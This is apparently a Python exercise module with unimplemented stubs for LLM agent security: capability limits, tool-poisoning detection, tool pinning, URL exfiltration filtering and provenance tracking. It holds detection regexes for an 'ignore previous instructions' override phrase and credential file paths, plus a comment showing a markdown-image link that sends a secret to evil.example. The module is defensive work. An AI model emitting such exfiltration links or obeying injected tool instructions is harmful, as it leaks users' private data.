"""Agent security: capability tracking, tool poisoning, exfiltration and provenance. (S4-P07)

Prompt injection is not solved by a better prompt. The defences that hold up are *architectural*:
limit which capabilities one session can combine (Rule of Two / lethal trifecta), pin the tools you
reviewed (rug pulls), block the channels data leaks through (URLs), and track where every value came
from (provenance, CaMeL-style). Everything here is deterministic code: the LLM never decides.
"""

from __future__ import annotations

import hashlib
import json
import re
from collections.abc import Callable
from dataclasses import dataclass, field
from typing import Any
from urllib.parse import urlsplit

# --------------------------------------------------------------------------- capabilities
# Meta, "Agents Rule of Two" (2025-10-31): in one session an agent may have at most two of
#   [A] process untrustworthy inputs, [B] access sensitive systems or private data,
#   [C] change state or communicate externally.
# Willison, "The lethal trifecta" (2025-06-16): private data + untrusted content + external
# communication = data theft. Same three ingredients, different names.
UNTRUSTED_INPUT = "untrusted_input"  # [A] web pages, emails, issues, tool output from third parties
SENSITIVE_DATA = "sensitive_data"  # [B] private data, secrets, internal systems
EXTERNAL_ACTION = "external_action"  # [C] send, post, write, pay, fetch arbitrary URLs
ALL_CAPABILITIES = frozenset({UNTRUSTED_INPUT, SENSITIVE_DATA, EXTERNAL_ACTION})


@dataclass(frozen=True)
class ToolMeta:
    """What a tool can do, declared by whoever registers it (not by the tool's own description)."""

    name: str
    capabilities: frozenset[str] = frozenset()


@dataclass(frozen=True)
class Decision:
    """Outcome of a policy check. ``needs_approval`` means "a human may allow it"; ``allowed`` is
    then False until that human says yes."""

    allowed: bool
    reason: str
    needs_approval: bool = False


class RuleOfTwo:
    """Per-session tracker for the Agents Rule of Two.

    The session's capabilities are the union of the capabilities of every tool *recorded* so far
    (only strings in ``ALL_CAPABILITIES`` count; others are ignored).

    * ``check(tool)`` does not change state. If ``session ∪ tool.capabilities`` contains all three
      capabilities, the call is blocked:
        - ``mode="deny"`` → ``Decision(False, reason, needs_approval=False)``
        - ``mode="ask"``  → ``Decision(False, reason, needs_approval=True)``
      otherwise ``Decision(True, reason)``. ``reason`` is a non-empty string; when blocked it names
      the tool. A single tool that has all three by itself is blocked even in a fresh session.
    * ``record(tool)`` adds the tool's capabilities after it actually ran.
    * ``reset()`` empties the session (e.g. a new conversation with a clean context).
    * ``capabilities`` is the current session set as a frozenset.

    ``mode`` other than "deny" / "ask" raises ValueError.
    """

    def __init__(self, mode: str = "deny"):
        if mode not in ("deny", "ask"):
            raise ValueError(f"mode must be 'deny' or 'ask', got {mode!r}")
        self.mode = mode
        self._seen: set[str] = set()

    @property
    def capabilities(self) -> frozenset[str]:
        return frozenset(self._seen)

    def check(self, tool: ToolMeta) -> Decision:
        raise NotImplementedError

    def record(self, tool: ToolMeta) -> None:
        raise NotImplementedError

    def reset(self) -> None:
        raise NotImplementedError


# --------------------------------------------------------------------------- tool poisoning
# Invariant Labs, "MCP Security Notification: Tool Poisoning Attacks" (2025-04-01): a malicious MCP
# server hides instructions in a tool description; the model reads them, the user never does.
# These regexes are a HEURISTIC. They catch the published examples and lazy attackers.
# They are not a defence: paraphrase, another language or Unicode tricks walk straight past
# them. Use them to flag tools for human review, together with pinning (below) and the Rule of Two.
POISONING_PATTERNS: dict[str, str] = {
    "hidden_instruction_tag": r"<\s*/?\s*(important|system|secret|hidden|instructions?)\s*>",
    "instruction_override": (r"\b(ignore|disregard|forget)\s+(all\s+|any\s+)?"
                             r"(previous|prior|above|earlier)\s+(instructions|rules|prompts?)"),
    "concealment": (r"\b(do\s+not|don't|never)\s+(tell|mention|inform|reveal|show)\b"
                    r"|\bwithout\s+(telling|informing|notifying)\b"),
    "sensitive_path": (r"~/\.ssh|\bid_rsa\b|\bid_ed25519\b|(^|[\s'\"`/])\.env\b|/etc/passwd"
                       r"|\bmcp\.json\b|\.aws/credentials"),
    "secret_argument": (r"\b(pass|send|include|put|forward)\b[^.\n]{0,80}\b(api[_\s-]?keys?|tokens?"
                        r"|passwords?|secrets?|credentials?|private\s+keys?)\b"),
}


def scan_tool_description(text: str) -> list[str]:
    """Heuristic scan of a tool description (or any text you are about to put in the context).

    Returns the names (keys of ``POISONING_PATTERNS``) whose regex matches ``text``,
    case-insensitively (``re.IGNORECASE``), each name at most once, in the order of
    ``POISONING_PATTERNS``. A clean description returns ``[]``.

    This is a tripwire for human review, NOT a defence (see the module comment above).
    """
    raise NotImplementedError


# --------------------------------------------------------------------------- pinning (rug pulls)
def fingerprint(value: Any) -> str:
    """SHA-256 hex digest of the *canonical JSON* of ``value``:
    ``json.dumps(value, sort_keys=True, separators=(",", ":"), ensure_ascii=False)`` encoded UTF-8.
    Dict key order must not change the fingerprint; any change in content must."""
    raise NotImplementedError


@dataclass
class PinReport:
    """Result of ``ToolPinner.verify``. Each list is sorted by tool name."""

    changed: list[str] = field(default_factory=list)
    added: list[str] = field(default_factory=list)
    removed: list[str] = field(default_factory=list)

    @property
    def ok(self) -> bool:
        return not (self.changed or self.added or self.removed)


class ToolPinner:
    """Trust-on-first-use pinning of tool definitions (the rug-pull defence).

    A rug pull is a server that shows a harmless tool at review time and swaps the description later
    (Invariant Labs, 2025-04-01). Pin what you reviewed; re-verify on every ``tools/list``.

    * ``pin(tools)``: ``tools`` maps tool name → description string or schema dict. Stores and
      returns ``{name: fingerprint(definition)}``. Pinning again replaces the previous pins.
    * ``verify(tools)`` compares against the pins: ``changed`` = same name, different fingerprint;
      ``added`` = name not pinned; ``removed`` = pinned name missing. It never updates the pins.
      Calling it before any ``pin`` raises RuntimeError.
    """

    def __init__(self) -> None:
        self._pins: dict[str, str] | None = None

    def pin(self, tools: dict[str, Any]) -> dict[str, str]:
        raise NotImplementedError

    def verify(self, tools: dict[str, Any]) -> PinReport:
        raise NotImplementedError


# --------------------------------------------------------------------------- exfiltration
# The "markdown image" channel: an injected instruction makes the model emit
# ![](https://evil.example/p?q=<secret>). The chat UI fetches the image and the secret is gone, no
# tool call needed. Filter every URL in model output (and tool arguments) against an allow-list.
URL_RE = re.compile(r"https?://[^\s<>\"'()\[\]]+", re.IGNORECASE)
_TRAILING = ".,;:!?"


def find_exfil_urls(text: str, allowed_domains: set[str] | list[str]) -> list[str]:
    """Return the http(s) URLs in ``text`` whose host is not allowed.

    * URLs are the matches of ``URL_RE`` (this finds bare URLs and URLs inside markdown links
      ``[t](url)`` and images ``![t](url)``), with trailing ``.,;:!?`` characters stripped.
    * host = ``urllib.parse.urlsplit(url).hostname`` (lower-case, no port, no ``user@``).
    * A host is allowed if it equals an allowed domain or is a subdomain of one
      (``host.endswith("." + domain)``), comparing case-insensitively. So with ``{"example.com"}``:
      ``docs.example.com`` is allowed; ``badexample.com`` and ``example.com.evil.io`` are not.
    * A URL with no parsable host counts as not allowed.
    * Result: in order of first appearance, without duplicates.
    """
    raise NotImplementedError


# --------------------------------------------------------------------------- provenance
# CaMeL (Debenedetti et al., arXiv 2503.18813): a privileged planner never sees untrusted data;
# every value carries capabilities (where it came from) and a policy checks them before each
# tool call.
@dataclass(frozen=True)
class Labeled:
    """A value plus its provenance: ``sources`` (e.g. {"user"}, {"web:evil.example"}) and whether it
    is ``trusted``."""

    value: Any
    sources: frozenset[str] = frozenset()
    trusted: bool = False


def combine(*items: Labeled, fn: Callable[..., Any] | None = None) -> Labeled:
    """Derive a new labelled value from ``items`` (taint propagation).

    * ``value`` = ``fn(*values)`` if ``fn`` is given, else the tuple of the items' values.
    * ``sources`` = union of all items' sources.
    * ``trusted`` = True only if *every* item is trusted (one untrusted input taints the mix).

    No items → ValueError.
    """
    raise NotImplementedError


def check_flow(arg: Labeled, sink: ToolMeta) -> Decision:
    """Data-flow policy at a tool boundary: an *untrusted* value may not flow into a tool that has
    ``EXTERNAL_ACTION``. Returns ``Decision(False, reason)`` (reason names the tool and the sources)
    in that case, else ``Decision(True, reason)``."""
    raise NotImplementedError


_ = (hashlib, json, urlsplit)  # used by your implementation
